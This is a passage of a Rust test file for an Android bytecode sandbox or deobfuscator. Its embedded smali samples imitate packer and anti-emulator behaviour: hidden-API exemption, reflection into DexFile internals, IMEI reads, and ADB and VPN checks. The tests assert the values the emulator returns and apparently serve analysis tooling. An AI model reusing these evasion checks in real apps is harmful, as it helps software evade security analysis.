    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    check-cast v11, Ljava/lang/String;
    invoke-virtual {v12, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v12}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0

    :fail_loaded_apk
    const-string v0, "FAIL:loaded_apk"
    return-object v0
    :fail_outer
    const-string v0, "FAIL:outer"
    return-object v0
    :fail_cl
    const-string v0, "FAIL:cl"
    return-object v0
    :fail_base
    const-string v0, "FAIL:base"
    return-object v0
    :fail_app
    const-string v0, "FAIL:app"
    return-object v0
    :fail_io
    const-string v0, "FAIL:io"
    return-object v0
    :fail_weak
    const-string v0, "FAIL:weak"
    return-object v0
    :fail_am
    const-string v0, "FAIL:am"
    return-object v0
    :fail_sparse
    const-string v0, "FAIL:sparse"
    return-object v0
.end method
"#;

#[test]
fn w16_activity_thread_loaded_apk_context_impl_weak_ref_and_array_map() {
    with_smali(
        &[
            ("W16RealApp.smali", W16_PACKER_APP_SMALI),
            ("W16GroupA.smali", W16_GROUP_A_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let ctx = W16ApkCtx {
                pkg: "com.w16.packer".to_owned(),
                certs: vec![vec![0xde, 0xad, 0xbe, 0xef]],
                apk_entries: HashMap::new(),
                res_ids: HashMap::new(),
            };
            let mid = find_method(
                p,
                "Ltest/W16GroupA;",
                "testRuntimeGraphAndContainers",
                "()Ljava/lang/String;",
            );
            let req = base_req(mid, Vec::new());
            let rep = eval_sandbox(p, &lift, None, Some(&ctx), &req);
            assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.value.as_ref().unwrap()),
                "com.w16.packer|sensor|/storage/emulated/0/Android/obb/com.w16.packer|com.w16.packer|v0-new"
            );
        },
    )
    .expect("smali test ran");
}

const W16_GROUP_BC_SMALI: &str = r#".class public Ltest/W16GroupBC;
.super Ljava/lang/Object;

.method public static testSigningBinderVmRuntimeAndDex()Ljava/lang/String;
    .registers 12
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v2

    # API 33 PackageInfoFlags.of(GET_SIGNING_CERTIFICATES) + SigningInfo
    sget v3, Landroid/content/pm/PackageManager;->GET_SIGNING_CERTIFICATES:I
    int-to-long v3, v3
    invoke-static {v3, v4}, Landroid/content/pm/PackageManager$PackageInfoFlags;->of(J)Landroid/content/pm/PackageManager$PackageInfoFlags;
    move-result-object v5
    invoke-virtual {v2, v1, v5}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;Landroid/content/pm/PackageManager$PackageInfoFlags;)Landroid/content/pm/PackageInfo;
    move-result-object v5
    iget-object v6, v5, Landroid/content/pm/PackageInfo;->signingInfo:Landroid/content/pm/SigningInfo;
    invoke-virtual {v6}, Landroid/content/pm/SigningInfo;->hasMultipleSigners()Z
    move-result v7
    if-nez v7, :fail_sig
    invoke-virtual {v6}, Landroid/content/pm/SigningInfo;->getSigningCertificateHistory()[Landroid/content/pm/Signature;
    move-result-object v6
    const/4 v7, 0x0
    aget-object v6, v6, v7
    invoke-virtual {v6}, Landroid/content/pm/Signature;->toCharsString()Ljava/lang/String;
    move-result-object v6

    # ApplicationInfoFlags + flags/uid/targetSdkVersion/metaData
    const-wide/16 v3, 0x80
    invoke-static {v3, v4}, Landroid/content/pm/PackageManager$ApplicationInfoFlags;->of(J)Landroid/content/pm/PackageManager$ApplicationInfoFlags;
    move-result-object v3
    invoke-virtual {v2, v1, v3}, Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;Landroid/content/pm/PackageManager$ApplicationInfoFlags;)Landroid/content/pm/ApplicationInfo;
    move-result-object v3
    iget v4, v3, Landroid/content/pm/ApplicationInfo;->flags:I
    const/high16 v8, 0x20000000
    if-ne v4, v8, :fail_flags
    iget v4, v3, Landroid/content/pm/ApplicationInfo;->uid:I
    const/16 v8, 0x278b
    if-ne v4, v8, :fail_flags

    # Process.isIsolated == false, is64Bit == true
    invoke-static {}, Landroid/os/Process;->isIsolated()Z
    move-result v4
    if-nez v4, :fail_proc
    invoke-static {}, Landroid/os/Process;->is64Bit()Z
    move-result v4
    if-eqz v4, :fail_proc

    # VMRuntime.getRuntime().setHiddenApiExemptions(...) + vmInstructionSet
    invoke-static {}, Ldalvik/system/VMRuntime;->getRuntime()Ldalvik/system/VMRuntime;
    move-result-object v4
    const/4 v8, 0x1
    new-array v9, v8, [Ljava/lang/String;
    const-string v10, "L"
    aput-object v10, v9, v7
    invoke-virtual {v4, v9}, Ldalvik/system/VMRuntime;->setHiddenApiExemptions([Ljava/lang/String;)V
    invoke-virtual {v4}, Ldalvik/system/VMRuntime;->vmInstructionSet()Ljava/lang/String;
    move-result-object v4

    # BinderInternal -> ServiceManagerNative -> IServiceManager.getService -> IPackageManager$Stub.asInterface -> getPackageInfo
    invoke-static {}, Lcom/android/internal/os/BinderInternal;->getContextObject()Landroid/os/IBinder;
    move-result-object v9
    invoke-static {v9}, Landroid/os/ServiceManagerNative;->asInterface(Landroid/os/IBinder;)Landroid/os/IServiceManager;
    move-result-object v9
    const-string v10, "package"
    invoke-interface {v9, v10}, Landroid/os/IServiceManager;->getService(Ljava/lang/String;)Landroid/os/IBinder;
    move-result-object v9
    invoke-static {v9}, Landroid/content/pm/IPackageManager$Stub;->asInterface(Landroid/os/IBinder;)Landroid/content/pm/IPackageManager;
    move-result-object v9
    invoke-interface {v9, v1, v7, v7}, Landroid/content/pm/IPackageManager;->getPackageInfo(Ljava/lang/String;II)Landroid/content/pm/PackageInfo;
    move-result-object v9
    iget-object v9, v9, Landroid/content/pm/PackageInfo;->versionName:Ljava/lang/String;

    # DexFile.getClassNameList(mCookie) via ClassLoader.pathList.dexElements[0].dexFile.mCookie
    invoke-virtual {v0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v10
    const-string v11, "dalvik.system.BaseDexClassLoader"
    invoke-static {v11}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v11
    const-string v5, "pathList"
    invoke-virtual {v11, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v5
    invoke-virtual {v5, v8}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v5, v10}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    const-string v10, "dalvik.system.DexPathList"
    invoke-static {v10}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v10
    const-string v11, "dexElements"
    invoke-virtual {v10, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v10
    invoke-virtual {v10, v8}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v10, v5}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, [Ljava/lang/Object;
    aget-object v5, v5, v7
    const-string v10, "dalvik.system.DexPathList$Element"
    invoke-static {v10}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v10
    const-string v11, "dexFile"
    invoke-virtual {v10, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v10
    invoke-virtual {v10, v8}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v10, v5}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    const-string v10, "dalvik.system.DexFile"
    invoke-static {v10}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v10
    const-string v11, "mCookie"
    invoke-virtual {v10, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v11
    invoke-virtual {v11, v8}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v11, v5}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    invoke-static {v5}, Ldalvik/system/DexFile;->getClassNameList(Ljava/lang/Object;)[Ljava/lang/String;
    move-result-object v5
    aget-object v5, v5, v7

    # AssetManager.list("") and Resources.getIdentifier(...)
    invoke-virtual {v0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v10
    const-string v11, ""
    invoke-virtual {v10, v11}, Landroid/content/res/AssetManager;->list(Ljava/lang/String;)[Ljava/lang/String;
    move-result-object v10
    const-string v11, ","
    invoke-static {v11, v10}, Landroid/text/TextUtils;->join(Ljava/lang/CharSequence;[Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v10

    invoke-virtual {v0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v0
    const-string v11, "app_secret"
    const-string v2, "string"
    invoke-virtual {v0, v11, v2, v1}, Landroid/content/res/Resources;->getIdentifier(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)I
    move-result v0

    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v3, "|"
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0

    :fail_sig
    const-string v0, "FAIL:sig"
    return-object v0
    :fail_flags
    const-string v0, "FAIL:flags"
    return-object v0
    :fail_proc
    const-string v0, "FAIL:proc"
    return-object v0
.end method
"#;

#[test]
fn w16_signing_info_api33_flags_vm_runtime_binder_and_dexfile_class_names() {
    with_smali(&[("W16GroupBC.smali", W16_GROUP_BC_SMALI)], |p| {
        let lift = lift_fn(p);
        let mut apk_entries = HashMap::new();
        apk_entries.insert("assets/a.bin".to_owned(), b"alpha".to_vec());
        apk_entries.insert("assets/sub/x.dat".to_owned(), b"x".to_vec());
        apk_entries.insert("assets/sub/y.dat".to_owned(), b"y".to_vec());
        apk_entries.insert("classes.dex".to_owned(), b"dex\n".to_vec());
        let mut res_ids = HashMap::new();
        res_ids.insert(
            (
                "app_secret".to_owned(),
                "string".to_owned(),
                "com.w16.packer".to_owned(),
            ),
            0x7f0a_0001_u32,
        );
        let ctx = W16ApkCtx {
            pkg: "com.w16.packer".to_owned(),
            certs: vec![vec![0xca, 0xfe, 0xba, 0xbe]],
            apk_entries,
            res_ids,
        };
        let mid = find_method(
            p,
            "Ltest/W16GroupBC;",
            "testSigningBinderVmRuntimeAndDex",
            "()Ljava/lang/String;",
        );
        let req = base_req(mid, Vec::new());
        let rep = eval_sandbox(p, &lift, None, Some(&ctx), &req);
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.value.as_ref().unwrap()),
            "cafebabe|arm64|9.16.0|test.W16GroupBC|a.bin,sub|2131361793"
        );
    })
    .expect("smali test ran");
}

const W16_GROUP_D_SMALI: &str = r#".class public Ltest/W16GroupD;
.super Ljava/lang/Object;

.method public static testAntiEmulatorAndUtils()Ljava/lang/String;
    .registers 14
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0

    # DisplayMetrics
    invoke-virtual {v0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v1
    invoke-virtual {v1}, Landroid/content/res/Resources;->getDisplayMetrics()Landroid/util/DisplayMetrics;
    move-result-object v1
    iget v2, v1, Landroid/util/DisplayMetrics;->widthPixels:I
    const/16 v3, 0x540
    if-ne v2, v3, :fail_dm
    iget v2, v1, Landroid/util/DisplayMetrics;->heightPixels:I
    const/16 v3, 0xbb0
    if-ne v2, v3, :fail_dm
    iget v2, v1, Landroid/util/DisplayMetrics;->densityDpi:I
    const/16 v3, 0x1e0
    if-ne v2, v3, :fail_dm

    # SensorManager
    sget-object v1, Landroid/content/Context;->SENSOR_SERVICE:Ljava/lang/String;
    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/hardware/SensorManager;
    const/4 v2, -0x1
    invoke-virtual {v1, v2}, Landroid/hardware/SensorManager;->getSensorList(I)Ljava/util/List;
    move-result-object v2
    invoke-interface {v2}, Ljava/util/List;->size()I
    move-result v2
    const/4 v3, 0x3
    if-ne v2, v3, :fail_sensor
    const/4 v2, 0x4
    invoke-virtual {v1, v2}, Landroid/hardware/SensorManager;->getDefaultSensor(I)Landroid/hardware/Sensor;
    move-result-object v1
    invoke-virtual {v1}, Landroid/hardware/Sensor;->getVendor()Ljava/lang/String;
    move-result-object v1

    # ActivityManager
    sget-object v2, Landroid/content/Context;->ACTIVITY_SERVICE:Ljava/lang/String;
    invoke-virtual {v0, v2}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Landroid/app/ActivityManager;
    invoke-virtual {v2}, Landroid/app/ActivityManager;->getRunningAppProcesses()Ljava/util/List;
    move-result-object v3
    const/4 v4, 0x0
    invoke-interface {v3, v4}, Ljava/util/List;->get(I)Ljava/lang/Object;
    move-result-object v3
    check-cast v3, Landroid/app/ActivityManager$RunningAppProcessInfo;
    iget v3, v3, Landroid/app/ActivityManager$RunningAppProcessInfo;->importance:I
    sget v5, Landroid/app/ActivityManager$RunningAppProcessInfo;->IMPORTANCE_FOREGROUND:I
    if-ne v3, v5, :fail_am
    new-instance v3, Landroid/app/ActivityManager$MemoryInfo;
    invoke-direct {v3}, Landroid/app/ActivityManager$MemoryInfo;-><init>()V
    invoke-virtual {v2, v3}, Landroid/app/ActivityManager;->getMemoryInfo(Landroid/app/ActivityManager$MemoryInfo;)V
    iget-boolean v5, v3, Landroid/app/ActivityManager$MemoryInfo;->lowMemory:Z
    if-nez v5, :fail_am
    invoke-static {}, Landroid/app/ActivityManager;->isUserAMonkey()Z
    move-result v5
    if-nez v5, :fail_am

    # ConnectivityManager + NetworkCapabilities
    sget-object v2, Landroid/content/Context;->CONNECTIVITY_SERVICE:Ljava/lang/String;
    invoke-virtual {v0, v2}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Landroid/net/ConnectivityManager;
    invoke-virtual {v2}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;
    move-result-object v3
    invoke-virtual {v2, v3}, Landroid/net/ConnectivityManager;->getNetworkCapabilities(Landroid/net/Network;)Landroid/net/NetworkCapabilities;
    move-result-object v3
    sget v5, Landroid/net/NetworkCapabilities;->TRANSPORT_WIFI:I
    invoke-virtual {v3, v5}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z
    move-result v5
    if-eqz v5, :fail_net
    sget v5, Landroid/net/NetworkCapabilities;->TRANSPORT_VPN:I
    invoke-virtual {v3, v5}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z
    move-result v5
    if-nez v5, :fail_net
    sget v5, Landroid/net/NetworkCapabilities;->NET_CAPABILITY_VALIDATED:I
    invoke-virtual {v3, v5}, Landroid/net/NetworkCapabilities;->hasCapability(I)Z
    move-result v5
    if-eqz v5, :fail_net
    invoke-virtual {v2}, Landroid/net/ConnectivityManager;->getActiveNetworkInfo()Landroid/net/NetworkInfo;
    move-result-object v2
    invoke-virtual {v2}, Landroid/net/NetworkInfo;->getTypeName()Ljava/lang/String;
    move-result-object v2

    # TelephonyManager
    sget-object v3, Landroid/content/Context;->TELEPHONY_SERVICE:Ljava/lang/String;
    invoke-virtual {v0, v3}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v3
    check-cast v3, Landroid/telephony/TelephonyManager;
    invoke-virtual {v3}, Landroid/telephony/TelephonyManager;->getNetworkOperatorName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v3}, Landroid/telephony/TelephonyManager;->getSimState()I
    move-result v6
    const/4 v7, 0x5
    if-ne v6, v7, :fail_tel
    invoke-virtual {v3}, Landroid/telephony/TelephonyManager;->getImei()Ljava/lang/String;
    move-result-object v3

    # Settings$Global
    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;
    move-result-object v6
    sget-object v7, Landroid/provider/Settings$Global;->ADB_ENABLED:Ljava/lang/String;
    invoke-static {v6, v7}, Landroid/provider/Settings$Global;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;)I
    move-result v7
    if-nez v7, :fail_settings
    sget-object v7, Landroid/provider/Settings$Global;->BOOT_COUNT:Ljava/lang/String;
    invoke-static {v6, v7}, Landroid/provider/Settings$Global;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;)I
    move-result v6
    const/16 v7, 0xc
    if-ne v6, v7, :fail_settings

    # Environment + Intent flags/package + TextUtils + Pair + ComponentName + Build extras
    invoke-static {}, Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;
    move-result-object v6
    invoke-virtual {v6}, Ljava/io/File;->getPath()Ljava/lang/String;
    move-result-object v6
    new-instance v7, Landroid/content/Intent;
    sget-object v8, Landroid/content/Intent;->ACTION_VIEW:Ljava/lang/String;
    invoke-direct {v7, v8}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V
    sget v8, Landroid/content/Intent;->FLAG_ACTIVITY_NEW_TASK:I
    invoke-virtual {v7, v8}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;
    invoke-virtual {v7}, Landroid/content/Intent;->getFlags()I
    move-result v9
    if-ne v9, v8, :fail_intent
    const-string v8, "com.w16.target"
    invoke-virtual {v7, v8}, Landroid/content/Intent;->setPackage(Ljava/lang/String;)Landroid/content/Intent;
    invoke-virtual {v7}, Landroid/content/Intent;->getPackage()Ljava/lang/String;
    move-result-object v7

    const-string v8, "12345"
    invoke-static {v8}, Landroid/text/TextUtils;->isDigitsOnly(Ljava/lang/CharSequence;)Z
    move-result v8
    if-eqz v8, :fail_text
    const-string v8, "a.b.c"
    const-string v9, "\\."
    invoke-static {v8, v9}, Landroid/text/TextUtils;->split(Ljava/lang/String;Ljava/lang/String;)[Ljava/lang/String;
    move-result-object v8
    const-string v9, "-"
    invoke-static {v9, v8}, Landroid/text/TextUtils;->join(Ljava/lang/CharSequence;[Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v8

    invoke-static {v7, v8}, Landroid/util/Pair;->create(Ljava/lang/Object;Ljava/lang/Object;)Landroid/util/Pair;
    move-result-object v9
    iget-object v9, v9, Landroid/util/Pair;->second:Ljava/lang/Object;
    check-cast v9, Ljava/lang/String;

    new-instance v10, Landroid/content/ComponentName;
    const-string v11, "com.w16.Main"
    invoke-direct {v10, v0, v11}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/String;)V
    invoke-virtual {v10}, Landroid/content/ComponentName;->flattenToString()Ljava/lang/String;
    move-result-object v10

    # UUID.randomUUID() + SecureRandom deterministic PRNG
    invoke-static {}, Ljava/util/UUID;->randomUUID()Ljava/util/UUID;
    move-result-object v11
    invoke-virtual {v11}, Ljava/util/UUID;->toString()Ljava/lang/String;
    move-result-object v11
    invoke-virtual {v11}, Ljava/lang/String;->length()I
    move-result v12
    const/16 v13, 0x24
    if-ne v12, v13, :fail_uuid

    new-instance v12, Ljava/security/SecureRandom;
    invoke-direct {v12}, Ljava/security/SecureRandom;-><init>()V
    const/4 v13, 0x4
    new-array v13, v13, [B
    invoke-virtual {v12, v13}, Ljava/security/SecureRandom;->nextBytes([B)V
    const/16 v13, 0x64
    invoke-virtual {v12, v13}, Ljava/security/SecureRandom;->nextInt(I)I
    move-result v12
    if-ltz v12, :fail_rng
    if-ge v12, v13, :fail_rng

    # Build extras
    sget-object v12, Landroid/os/Build;->BOOTLOADER:Ljava/lang/String;
    sget-object v13, Landroid/os/Build$VERSION;->SECURITY_PATCH:Ljava/lang/String;

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v4, "|"
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0

    :fail_dm
    const-string v0, "FAIL:dm"
    return-object v0
    :fail_sensor
    const-string v0, "FAIL:sensor"
    return-object v0
    :fail_am
    const-string v0, "FAIL:am"
    return-object v0
    :fail_net
    const-string v0, "FAIL:net"
    return-object v0
    :fail_tel
    const-string v0, "FAIL:tel"
    return-object v0
    :fail_settings
    const-string v0, "FAIL:settings"
    return-object v0
    :fail_intent
    const-string v0, "FAIL:intent"
    return-object v0
    :fail_text
    const-string v0, "FAIL:text"
    return-object v0
    :fail_uuid
    const-string v0, "FAIL:uuid"
    return-object v0
    :fail_rng
    const-string v0, "FAIL:rng"
    return-object v0
.end method
"#;

#[test]
fn w16_anti_emulator_display_metrics_sensors_activity_connectivity_settings_and_utils() {
    with_smali(&[("W16GroupD.smali", W16_GROUP_D_SMALI)], |p| {
        let lift = lift_fn(p);
        let ctx = W16ApkCtx {
            pkg: "com.w16.packer".to_owned(),
            certs: Vec::new(),
            apk_entries: HashMap::new(),
            res_ids: HashMap::new(),
        };
        let mid = find_method(
            p,
            "Ltest/W16GroupD;",
            "testAntiEmulatorAndUtils",
            "()Ljava/lang/String;",
        );
        let req = base_req(mid, Vec::new());
        let rep1 = eval_sandbox(p, &lift, None, Some(&ctx), &req);
        let rep2 = eval_sandbox(p, &lift, None, Some(&ctx), &req);
        assert_eq!(rep1.status, EvalStatus::Returned, "{rep1:?}");
        assert_eq!(rep2.status, EvalStatus::Returned, "{rep2:?}");
        let s1 = wire_text(rep1.value.as_ref().unwrap());
        let s2 = wire_text(rep2.value.as_ref().unwrap());
        assert_eq!(s1, s2, "UUID and SecureRandom must be deterministic across runs");
        assert!(
            s1.starts_with(
                "Bosch|WIFI|T-Mobile|358240051111110|/storage/emulated/0|a-b-c|com.w16.packer/com.w16.Main|ripcurrent-14.5-12023176|2024-08-05|"
            ),
            "unexpected result: {s1}"
        );
        let uuid_part = s1.rsplit('|').next().unwrap();
        assert_eq!(uuid_part.len(), 36);
        assert_eq!(uuid_part.as_bytes()[14], b'4', "UUID must be RFC4122 v4: {uuid_part}");
    })
    .expect("smali test ran");
}

const W16_PURE_FOLD_SMALI: &str = r#".class public Ltest/W16PureFold;
.super Ljava/lang/Object;

.method public static pfAppGlobals()Ljava/lang/String;
    .registers 1
    invoke-static {}, Landroid/app/AppGlobals;->getInitialPackage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static pfVmRuntime()Ldalvik/system/VMRuntime;
    .registers 1
    invoke-static {}, Ldalvik/system/VMRuntime;->getRuntime()Ldalvik/system/VMRuntime;
    move-result-object v0
    return-object v0
.end method

.method public static pfProcessIsolated()Z
    .registers 1
    invoke-static {}, Landroid/os/Process;->isIsolated()Z
    move-result v0
    return v0
.end method

.method public static pfBinder()Landroid/os/IBinder;
    .registers 1
    invoke-static {}, Lcom/android/internal/os/BinderInternal;->getContextObject()Landroid/os/IBinder;
    move-result-object v0
    return-object v0
.end method

.method public static pfEnvironment()Ljava/lang/String;
    .registers 1
    invoke-static {}, Landroid/os/Environment;->getExternalStorageState()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static pfUuid()Ljava/lang/String;
    .registers 1
    invoke-static {}, Ljava/util/UUID;->randomUUID()Ljava/util/UUID;
    move-result-object v0
    invoke-virtual {v0}, Ljava/util/UUID;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static pfSecureRandom()I
    .registers 2
    new-instance v0, Ljava/security/SecureRandom;
    invoke-direct {v0}, Ljava/security/SecureRandom;-><init>()V
    invoke-virtual {v0}, Ljava/security/SecureRandom;->nextInt()I
    move-result v1
    return v1
.end method

.method public static pfArrayMap()I
    .registers 2
    new-instance v0, Landroid/util/ArrayMap;
    invoke-direct {v0}, Landroid/util/ArrayMap;-><init>()V
    invoke-virtual {v0}, Landroid/util/ArrayMap;->size()I
    move-result v1
    return v1
.end method

.method public static pfSparseArray()I
    .registers 2
    new-instance v0, Landroid/util/SparseArray;
    invoke-direct {v0}, Landroid/util/SparseArray;-><init>()V
    invoke-virtual {v0}, Landroid/util/SparseArray;->size()I
    move-result v1
    return v1
.end method

.method public static pfWeakRef()Ljava/lang/Object;
    .registers 2
    new-instance v0, Ljava/lang/ref/WeakReference;
    const-string v1, "x"
    invoke-direct {v0, v1}, Ljava/lang/ref/WeakReference;-><init>(Ljava/lang/Object;)V
    invoke-virtual {v0}, Ljava/lang/ref/WeakReference;->get()Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method

.method public static pfPair()Landroid/util/Pair;
    .registers 2
    const-string v0, "a"
    const-string v1, "b"
    invoke-static {v0, v1}, Landroid/util/Pair;->create(Ljava/lang/Object;Ljava/lang/Object;)Landroid/util/Pair;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w16_pure_fold_isolation_for_packer_sdk_models() {
    with_smali(&[("W16PureFold.smali", W16_PURE_FOLD_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();

        for (name, desc) in [
            ("pfAppGlobals", "()Ljava/lang/String;"),
            ("pfVmRuntime", "()Ldalvik/system/VMRuntime;"),
